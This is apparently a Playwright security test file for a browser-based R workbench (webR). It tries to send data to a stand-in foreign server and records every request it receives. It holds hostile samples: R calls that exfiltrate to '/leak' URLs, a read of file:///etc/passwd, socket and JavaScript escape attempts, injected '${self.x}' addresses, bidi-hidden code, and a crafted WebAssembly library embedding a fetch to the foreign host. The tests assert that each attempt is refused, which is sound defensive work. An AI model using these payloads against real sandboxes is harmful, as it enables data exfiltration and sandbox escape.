"""Attacks from R code against the workbench, in Chromium with the bundled webR engine (real R).

A second local server plays the foreign site: every request that reaches it is recorded, so the checks
do not rely on error messages alone. Run from a checkout with Python Playwright and Chromium installed.
CHROMIUM selects the browser executable. ARS_ROOT can point to an extracted ZIP.
"""

import ast
import functools
import gzip
import http.server
import io
import json
import os
import re
import tarfile
import threading
import time

from playwright.sync_api import expect, sync_playwright
from served import ROOT, SITE, Served

FIXTURE = ROOT / 'tests/fixtures/repo'
SEEN = []
CAUGHT = 'error=function(e) conditionMessage(e), warning=function(w) conditionMessage(w)'
# Printed only when the attempt went through; written so that the echo of the command does not contain it.
DONE = 'paste0("RIU", "SCITO")'


def image(archive):
    """The archive as the webR repository serves it: also a file-system image. An index of its files, by
    position in the uncompressed archive, is the last entry; webr::install() mounts such an archive
    instead of unpacking it."""
    raw = gzip.decompress(archive)
    with tarfile.open(fileobj=io.BytesIO(raw)) as tar:
        members = tar.getmembers()
    files = [
        {'filename': m.name[m.name.index('/') :], 'start': m.offset_data, 'end': m.offset_data + m.size}
        for m in members
        if m.isfile()
    ]
    end = max(m.offset_data + -(-m.size // 512) * 512 for m in members)
    index = json.dumps({'files': files}).encode()
    entry = tarfile.TarInfo('.vfs-index.json')
    entry.size = len(index)
    return gzip.compress(
        raw[:end] + entry.tobuf(tarfile.USTAR_FORMAT) + index + bytes(-len(index) % 512 + 1024), mtime=0
    )


def library(text):
    """The smallest WebAssembly library that carries one text of JavaScript the way compiled packages do
    (an EM_ASM constant of Emscripten): the engine evaluates the text while it loads the library."""

    def leb(n, signed=False):
        out = bytearray()
        while True:
            byte, n = n & 0x7F, n >> 7
            last = n == 0 and not (signed and byte & 0x40)
            out.append(byte | (0 if last else 0x80))
            if last:
                return bytes(out)

    name = lambda label: leb(len(label)) + label.encode()
    section = lambda kind, body: bytes([kind]) + leb(len(body)) + body
    const = lambda value: bytes([0x7F, 0, 0x41]) + leb(value, True) + b'\x0b'  # an immutable i32
    data = text.encode() + b'\0'
    memory = leb(len(data)) + bytes(3)  # size of the data; alignment and table are not used
    return (
        b'\0asm'
        + bytes([1, 0, 0, 0])
        + section(0, name('dylink.0') + bytes([1]) + leb(len(memory)) + memory)
        + section(
            2,
            leb(2)
            + name('env')
            + name('memory')
            + bytes([2, 0, 0])
            + name('env')
            + name('__memory_base')
            + bytes([3, 0x7F, 0]),
        )
        + section(6, leb(2) + const(0) + const(len(data)))
        + section(7, leb(2) + name('__start_em_asm') + bytes([3, 1]) + name('__stop_em_asm') + bytes([3, 2]))
        + section(11, leb(1) + bytes([0, 0x23, 0, 0x0B]) + leb(len(data)) + data)
    )


def listed():
    """The texts that libraries of packages may carry, from assets/common/r-worker.js, as the libraries hold them:
    without the function the engine wraps around each one."""
    source = (SITE / 'assets/common/r-worker.js').read_text(encoding='utf-8')
    block = source[source.index('const LIBRARIES = new Set([') :]
    texts = [
        ast.literal_eval(line.strip().rstrip(','))
        for line in block[: block.index(']);')].splitlines()
        if line.strip().startswith(("'", '"'))
    ]
    return [re.fullmatch(r'\((?:\$\d+(?:,\$\d+)*)?\) => \{ (.*) \};', text, re.S).group(1) for text in texts]


# A second package repository, which exists only in the answers of the local server: the archives of
# tests/fixtures/repo turned into file-system images.
IMAGES = 'immagini'
IMAGE_FILES = {
    f'/{IMAGES}/{file.relative_to(FIXTURE).as_posix()}': image(file.read_bytes())
    if file.suffix == '.tgz'
    else file.read_bytes()
    for file in FIXTURE.rglob('*')
    if file.is_file() and file.suffix != '.R'
}


class Quiet(Served):
    """The laboratory, with the repository of images beside its files."""

    def log_message(self, *args):
        pass

    def do_GET(self):
        body = IMAGE_FILES.get(self.path)
        if body is None:
            return super().do_GET()
        self.send_response(200)
        self.send_header('Content-Type', 'application/octet-stream')
        self.send_header('Content-Length', str(len(body)))
        self.end_headers()
        self.wfile.write(body)


class Foreign(http.server.BaseHTTPRequestHandler):
    """A site outside the laboratory. It answers every request and allows any origin to read it."""

    def log_message(self, *args):
        pass

    def do_GET(self):
        SEEN.append(self.command + ' ' + self.path)
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.send_header('Content-Type', 'text/plain')
        self.end_headers()
        self.wfile.write(b'ricevuto\n')

    do_POST = do_HEAD = do_OPTIONS = do_GET


def report(text):
    print('PASS ' + text, flush=True)


def idle(page, timeout=120000):
    expect(page.locator('#run-all')).to_be_enabled(timeout=timeout)


def console(page):
    def run(code, wait=0.0):
        # Start from an empty console: what is read afterwards belongs to this command only.
        page.locator('#clear-console').click()
        page.locator('#console-input').fill(code)
        page.locator('#console-input').press('Enter')
        idle(page)
        if wait:
            time.sleep(wait)
        return page.locator('#console-output').inner_text()

    return run


def databases(page):
    return sorted(page.evaluate('indexedDB.databases().then(all => all.map(d => d.name))'))


def attacks(page, state, app, foreign):
    """Hostile code runs and the user refuses every request for a site."""
    r = console(page)
    idle(page)
    assert '[1] 55' in r('print(sum(1:10))')
    stores, caches = databases(page), page.evaluate('caches.keys()')
    assert stores == ['GeoStat-Lab-R-v1'], stores

    # 1. Other sites: every route R has to the network.
    out = r(f'x <- readLines("{foreign}/leak?d=progetto", warn = FALSE)')
    assert 'cannot open the connection' in out and f'Sito non autorizzato: {foreign}.' in out, out
    assert (
        len(state['dialogs']) == 1
        and foreign in state['dialogs'][0]
        and 'progetto aperto' in state['dialogs'][0]
    ), state['dialogs']
    for code in [
        f'download.file("{foreign}/leak-file", "x.txt", quiet = TRUE)',
        f'con <- url("{foreign}/leak-url"); readLines(con)',
        f'read.csv("{foreign}/leak.csv")',
        f'source("{foreign}/leak.R")',
        f'load(url("{foreign}/leak.RData"))',
        f'utils::available.packages(repos = "{foreign}")',
        f'webr::install("pacchettoFinto", repos = "{foreign}/")',
        f'install.packages("pacchettoFinto", repos = "{foreign}/")',
        f'dir.create("/img", showWarnings = FALSE); webr::mount("/img", "{foreign}/library.data")',
        f'download.file("{foreign}/leak-headers", "x.txt", quiet = TRUE, headers = c(Dato = "progetto"))',
    ]:
        out = r(f'print(tryCatch({{{code}; {DONE}}}, {CAUGHT}))')
        assert 'RIUSCITO' not in out, out
    out = r(f'print(tryCatch(readLines("{foreign}/leak-again"), {CAUGHT}))')
    assert (
        'cannot open the connection' in out
        and f'Sito non autorizzato in questa sessione di R: {foreign}.' in out
    ), out
    assert len(state['dialogs']) == 1, 'a refused site is not proposed again in the same session of R'
    for address in [
        'ftp://127.0.0.1/x',
        f'{foreign}`+self.x+`',
        foreign + '/${self.x}',
        f'{app}x`+self.x+`',
        app + '${self.x}',
    ]:
        out = r(f'print(tryCatch({{readLines("{address}", warn = FALSE); {DONE}}}, {CAUGHT}))')
        assert (
            'RIUSCITO' not in out
            and 'Il motore R ha chiesto un indirizzo che il laboratorio non consente.' in out
        ), out
    # file: addresses never leave the engine: R resolves them in its own virtual file system.
    out = r(f'print(tryCatch({{readLines("file:///etc/passwd", warn = FALSE); {DONE}}}, {CAUGHT}))')
    assert 'RIUSCITO' not in out and 'cannot open file' in out, out
    before = len(state['errors'])
    out = r(
        f'print(tryCatch({{s <- socketConnection("127.0.0.1", {foreign.rsplit(":", 1)[1]}, open = "r+", timeout = 2); writeLines("GET /leak-socket HTTP/1.0", s); close(s); {DONE}}}, {CAUGHT}))',
        1.0,
    )
    assert 'RIUSCITO' not in out, out
    # R sockets do not open in this build; if a later engine forwards them to the page as WebSocket
    # requests, the policy of the page refuses them and reports it on the console.
    del state['errors'][before:]
    assert SEEN == [], SEEN
    report('other sites: 19 attempts from R refused, nothing reached the foreign server')

    # 2. JavaScript from R.
    for script in [
        '1 + 1',
        f"fetch('{foreign}/leak-js', {{mode: 'no-cors'}}); 1",
        "caches.open('lab-r-finta').then(c => c.put('/finto', new Response('x'))); 1",
        "indexedDB.open('GeoStat-Lab-R-v1'); 1",
        f"importScripts('{foreign}/leak.js'); 1",
        "new Function('return 1')()",
        f"new Worker('{foreign}/w.js'); 1",
        'self.eval = null; 1',
    ]:
        out = r(f'print(tryCatch({{webr::eval_js("{script}"); {DONE}}}, {CAUGHT}))', 0.3)
        assert (
            'Ars Programmandi: il motore R non può eseguire JavaScript in questo laboratorio.' in out
            and 'RIUSCITO' not in out
        ), out
    out = r('webr::eval_js("1 + 1")')
    assert 'non può eseguire JavaScript' in out, out
    for symbol in [
        'emscripten_run_script',
        'emscripten_run_script_int',
        'emscripten_async_wget',
        'emscripten_create_worker',
        'emscripten_idb_async_store',
    ]:
        out = r(f'print(tryCatch({{.C("{symbol}", "self.x = 1"); {DONE}}}, {CAUGHT}))')
        assert 'RIUSCITO' not in out, out
    assert SEEN == [] and page.evaluate('caches.keys()') == caches and databases(page) == stores
    report(
        'JavaScript from R: webr::eval_js and direct engine symbols refused, site cache and databases untouched'
    )

    # 3. Persistence chosen by R code.
    for code in [
        'dir.create("/persistente"); webr::mount("/persistente", type = "IDBFS")',
        'webr::syncfs(FALSE)',
        'webr::syncfs(TRUE)',
    ]:
        out = r(f'print(tryCatch({{{code}; {DONE}}}, {CAUGHT}))', 0.3)
        assert (
            'non si possono montare o sincronizzare archivi persistenti' in out and 'RIUSCITO' not in out
        ), out
    assert databases(page) == stores
    report('persistence: IDBFS mount and syncfs from R end as R errors, no database created')

    # 4. Text-direction characters can make a comment read as code. R refuses them in strings and
    #    names but accepts them in comments: the laboratory asks before running such code.
    asked = len(state['dialogs'])
    hidden = 'traccia <- "prima" # \u202e ;"opod" -< aiccart \u2066\nprint(traccia)'
    out = r(hidden)
    assert (
        len(state['dialogs']) == asked + 1
        and 'U+202E' in state['dialogs'][-1]
        and 'direzione del testo' in state['dialogs'][-1]
    ), state['dialogs'][-1:]
    assert '[1]' not in out, out
    expect(page.locator('#status')).to_contain_text('Esecuzione annullata')
    assert 'non trovato' in r('print(tryCatch(traccia, error = function(e) "non trovato"))')
    state['accept'] = True
    assert '[1] "prima"' in r(hidden) and len(state['dialogs']) == asked + 2
    state['accept'] = False
    report('hidden text-direction characters: execution waits for an explicit confirmation')

    # 5. The page itself starts no other worker, and ordinary work is intact after the attacks.
    refused = page.evaluate(
        """() => ["data:text/javascript,1", URL.createObjectURL(new Blob(["1"])), "assets/common/r-worker.js", "vendor/webr/webr-worker.js?x=1", "%s/w.js"].map(url => {
        try { new Worker(url).terminate(); return "started"; } catch (error) { return error.name; } })"""
        % foreign
    )
    assert refused == ['SecurityError'] * 5, refused
    out = r(
        f'print(length(readLines("{app}manifest.webmanifest", warn = FALSE)) > 0); hist(rnorm(50)); writeLines("a", "prova.txt"); print(file.exists("prova.txt")); print(nrow(mtcars))'
    )
    assert out.count('[1] TRUE') == 2 and '[1] 32' in out and 'grafico' in out, out
    assert state['errors'] == [], state['errors']
    assert SEEN == [] and page.evaluate('caches.keys()') == caches and databases(page) == stores
    report('page refuses any other worker; same-origin read, plot, files and session work after the attacks')


def consent(page, state, app, foreign):
    """The user agrees to one site: only that site opens, and only until R restarts."""
    r = console(page)
    idle(page)
    del SEEN[:]
    state['accept'] = True
    out = r(f'x <- readLines("{foreign}/dati.csv", warn = FALSE)')
    assert 'cannot open the connection' in out and SEEN == [], (out, SEEN)
    assert len(state['dialogs']) == 1 and foreign in state['dialogs'][0]
    assert f'Sito autorizzato fino al prossimo riavvio di R: {foreign}.' in out, out
    out = r(f'x <- readLines("{foreign}/dati.csv", warn = FALSE); print(x)')
    assert '[1] "ricevuto"' in out and SEEN == ['GET /dati.csv'], (out, SEEN)
    port = int(foreign.rsplit(':', 1)[1])
    other = f'http://127.0.0.1:{port + 1}' if port < 65535 else f'http://127.0.0.1:{port - 1}'
    state['accept'] = False
    out = r(f'print(tryCatch({{readLines("{other}/x", warn = FALSE); {DONE}}}, {CAUGHT}))')
    assert f'Sito non autorizzato: {other}.' in out and 'RIUSCITO' not in out, out
    out = r(f'print(tryCatch({{webr::eval_js("1"); {DONE}}}, {CAUGHT}))')
    assert 'non può eseguire JavaScript' in out and 'RIUSCITO' not in out, out
    report('consent: the site opens after the user agrees, another site and JavaScript stay refused')

    page.reload()
    idle(page)
    del state['dialogs'][:]
    out = r(f'print(tryCatch({{readLines("{foreign}/dopo-riavvio", warn = FALSE); {DONE}}}, {CAUGHT}))')
    assert (
        f'Sito non autorizzato: {foreign}.' in out and 'RIUSCITO' not in out and SEEN == ['GET /dati.csv']
    ), (out, SEEN)
    assert len(state['dialogs']) == 1 and foreign in state['dialogs'][0]
    assert state['errors'] == [], state['errors']
    report('consent ends with the session of R: after a restart the same site is refused again')


def endurance(page, state, app, foreign):
    """A refusal leaves the engine intact, from the first command of a session and when repeated.
    (An R error raised inside a url() read made webR free a buffer it had not set: the first refused
    read of a session stopped the engine with an out-of-bounds memory access.)"""
    r = console(page)
    idle(page)
    out = r(f'print(tryCatch({{readLines("{foreign}/primo", warn = FALSE); {DONE}}}, {CAUGHT}))')
    assert 'cannot open the connection' in out and 'RIUSCITO' not in out and 'memory' not in out, out
    caught = 'error = function(e) "E", warning = function(w) "W"'
    for code, expected in [
        (f'readLines("{foreign}/x", warn = FALSE)', 'E'),
        (f'readLines("{foreign}/${{x}}", warn = FALSE)', 'E'),
        ('readLines("ftp://127.0.0.1/x", warn = FALSE)', 'E'),
        (f'download.file("{foreign}/x", "x.bin", quiet = TRUE)', 'W'),
        ('webr::eval_js("1")', 'E'),
        ('webr::syncfs(FALSE)', 'E'),
    ]:
        out = r(
            f'esiti <- character(); for (i in 1:300) esiti[i] <- tryCatch({{{code}; "riuscito"}}, {caught}); print(table(esiti))'
        )
        assert f'{expected} \n300' in out.replace('\r', '') and 'memory' not in out, out
    out = r(
        'print(sum(1:10)); hist(rnorm(50)); m <- lm(mpg ~ wt, mtcars); print(round(coef(m)[[2]], 2)); gc(); print(nrow(mtcars))'
    )
    assert '[1] 55' in out and '[1] -5.34' in out and '[1] 32' in out and 'grafico' in out, out
    assert SEEN == [], SEEN
    assert state['errors'] == [], state['errors']
    report(
        'endurance: a refused read as first command, then 1800 refusals of six kinds, leave the engine working'
    )


def packages(page, state, app, foreign):
    """Installing a package still works: index, archive and loading, from a repository laid out like the
    webR one. tests/fixtures/repo holds a package of plain R code; BUILD.R in that folder rebuilds it."""
    r = console(page)
    idle(page)
    del SEEN[:]
    out = r(
        f'webr::install("minipkg", repos = "{app}tests/fixtures/repo"); library(minipkg); print(saluto()); print(as.character(packageVersion("minipkg")))'
    )
    assert '[1] "ciao dal pacchetto di prova"' in out and '[1] "1.0"' in out, out
    out = r(
        f'remove.packages("minipkg"); install.packages("minipkg", repos = "{app}tests/fixtures/repo"); print(minipkg::saluto())'
    )
    assert '[1] "ciao dal pacchetto di prova"' in out, out
    # The index is looked for as PACKAGES.rds and PACKAGES.gz first: the fixture has only PACKAGES.
    missing = [e for e in state['errors'] if 'PACKAGES' in e or 'Failed to load resource' in e]
    assert len(missing) == len(state['errors']), state['errors']
    del state['errors'][:]
    out = r(
        f'print(tryCatch({{webr::install("minipkg", repos = "{foreign}/tests/fixtures/repo", lib = tempdir()); {DONE}}}, {CAUGHT}))'
    )
    assert f'Sito non autorizzato: {foreign}.' in out and 'RIUSCITO' not in out and SEEN == [], (out, SEEN)
    assert state['errors'] == [], state['errors']
    report(
        'packages: a real package installs from a webR-style repository on a permitted site and loads; the same repository elsewhere is refused'
    )


def libraries(page, state, app, foreign):
    """What the packages of the real repository add to a package of plain R code: archives that are also
    file-system images, which webr::install() mounts, and compiled libraries with JavaScript text of
    their own (s2, which sf needs, is one)."""
    r = console(page)
    idle(page)
    del SEEN[:]
    out = r(
        'lib <- file.path(tempdir(), "montati"); dir.create(lib); avvisi <- character(); '
        f'withCallingHandlers(webr::install("minipkg", repos = "{app}{IMAGES}", lib = lib), '
        'warning = function(w) { avvisi <<- c(avvisi, conditionMessage(w)); invokeRestart("muffleWarning") }); print(grep("Falling back", avvisi, value = TRUE)); '
        'print(file.exists(file.path(lib, c("minipkg/DESCRIPTION", ".vfs-index.json")))); .libPaths(c(lib, .libPaths())); library(minipkg); print(saluto()); '
        'unloadNamespace("minipkg"); webr::unmount(file.path(lib, "minipkg")); print(length(list.files(file.path(lib, "minipkg"))))'
    )
    # No fallback to unpacking, nothing unpacked beside the package, and a mount to undo afterwards.
    assert 'character(0)\n[1]  TRUE FALSE\n[1] "ciao dal pacchetto di prova"\n[1] 0' in out.replace(
        '\r', ''
    ), out
    missing = [e for e in state['errors'] if 'PACKAGES' in e or 'Failed to load resource' in e]
    assert len(missing) == len(state['errors']), state['errors']
    del state['errors'][:]
    report(
        'libraries: an archive that is also a file-system image, as in the webR repository, is mounted and its package loads'
    )
    load = lambda text, label: (
        'p <- file.path(tempdir(), "%s.so"); writeBin(as.raw(c(%s)), p); print(tryCatch({dyn.load(p); %s}, error = function(e) conditionMessage(e)))'
        % (label, ','.join(map(str, library(text))), DONE)
    )
    texts = listed()
    assert len(texts) == 4, texts
    for number, text in enumerate(texts):
        out = r(load(text, f'nota{number}'))
        assert 'RIUSCITO' in out, out
    assert state['unlisted'] == [], state['unlisted']
    out = r(load("{ self.fetch('" + foreign + "/libreria'); }", 'ignota'))
    assert (
        'non può caricare questa libreria: contiene JavaScript che il laboratorio non ha verificato.' in out
        and 'RIUSCITO' not in out
        and SEEN == []
    ), (out, SEEN)
    # The refused text is on the console of the engine, for whoever maintains the list.
    assert all('/libreria' in text for text in state['unlisted']), state['unlisted']
    del state['unlisted'][:]
    out = r('print(sum(1:10))')
    assert '[1] 55' in out and state['errors'] == [], (out, state['errors'])
    report(
        'libraries: the JavaScript text of s2, later and sodium loads with its library; a library with other text is refused and R keeps working'
    )


def engine_interface(page, state, app, foreign):
    """A second engine started from the page goes through the same confinement; the laboratory's own
    route to persistent storage (the package cache) keeps working."""
    idle(page)
    result = page.evaluate("""async () => {
      const {WebR, ChannelType} = await import('./vendor/webr/webr.mjs');
      const engine = new WebR({baseUrl: new URL('vendor/webr/', location.href).href, channelType: ChannelType.PostMessage});
      await engine.init();
      const out = {};
      out.script = await engine.evalRString('tryCatch({webr::eval_js("1 + 1"); "RIUSCITO"}, error = function(e) conditionMessage(e))');
      out.mount = await engine.evalRString('tryCatch({dir.create("/da-r"); webr::mount("/da-r", type = "IDBFS"); "RIUSCITO"}, error = function(e) conditionMessage(e))');
      await engine.FS.mkdir('/prova-cache');
      await engine.FS.mount('IDBFS', {}, '/prova-cache');
      await engine.FS.writeFile('/prova-cache/a.txt', new TextEncoder().encode('ciao'));
      await engine.FS.syncfs(false);
      await new Promise(resolve => setTimeout(resolve, 500));
      out.stores = (await indexedDB.databases()).map(d => d.name + '@' + d.version).sort();
      engine.close();
      await new Promise(resolve => setTimeout(resolve, 300));
      out.removed = await new Promise(resolve => { const q = indexedDB.deleteDatabase('/prova-cache'); q.onsuccess = () => resolve('ok'); q.onerror = q.onblocked = () => resolve('no'); });
      return out; }""")
    assert 'non può eseguire JavaScript' in result['script'], result
    assert 'archivi persistenti' in result['mount'], result
    assert result['stores'] == ['/prova-cache@21', 'GeoStat-Lab-R-v1@1'] and result['removed'] == 'ok', result
    assert state['errors'] == [], state['errors']
    report(
        'a second engine started by the page is confined as well; the IDBFS route of the package cache works'
    )


def main():
    servers = [
        http.server.ThreadingHTTPServer(('127.0.0.1', 0), functools.partial(Quiet, directory=str(SITE))),
        http.server.ThreadingHTTPServer(('127.0.0.1', 0), Foreign),
    ]
    for server in servers:
        threading.Thread(target=server.serve_forever, daemon=True).start()
    app, foreign = ['http://127.0.0.1:%d' % server.server_address[1] for server in servers]
    app += '/'
    with sync_playwright() as p:
        browser = p.chromium.launch(
            executable_path=os.environ.get('CHROMIUM', '/usr/bin/chromium'), args=['--disable-dev-shm-usage']
        )
        for scenario in (attacks, endurance, consent, packages, libraries, engine_interface):
            context = browser.new_context(viewport={'width': 1440, 'height': 900})
            page = context.new_page()
            state = {'errors': [], 'dialogs': [], 'accept': False, 'unlisted': []}
            page.on(
                'console',
                lambda m, s=state: (
                    s['errors'].append(m.text)
                    if m.type == 'error' and 'repo.r-wasm.org' not in m.text
                    else None
                ),
            )
            # The engine reports on its console any JavaScript of its own that the confinement does not list.
            page.on(
                'console',
                lambda m, s=state: s['unlisted'].append(m.text) if 'JavaScript rifiutato' in m.text else None,
            )
            page.on('pageerror', lambda e, s=state: s['errors'].append(str(e)))
            page.on(
                'dialog',
                lambda d, s=state: (
                    s['dialogs'].append(d.message),
                    d.accept() if s['accept'] else d.dismiss(),
                ),
            )
            page.goto(app + 'r.html')
            try:
                scenario(page, state, app, foreign)
                assert state['unlisted'] == [], state['unlisted']
            except Exception:
                print(
                    'STATUS:',
                    page.locator('#status').inner_text(),
                    '\nERRORS:',
                    state['errors'][:5],
                    '\nUNLISTED:',
                    state['unlisted'][:3],
                    '\nSEEN:',
                    SEEN,
                    flush=True,
                )
                raise
            context.close()
        print('Browser:', browser.version, flush=True)
        browser.close()
    for server in servers:
        server.shutdown()
        server.server_close()
    print('PASS: confinamento del motore R, 12 verifiche con R reale e un sito estraneo')


if __name__ == '__main__':
    main()
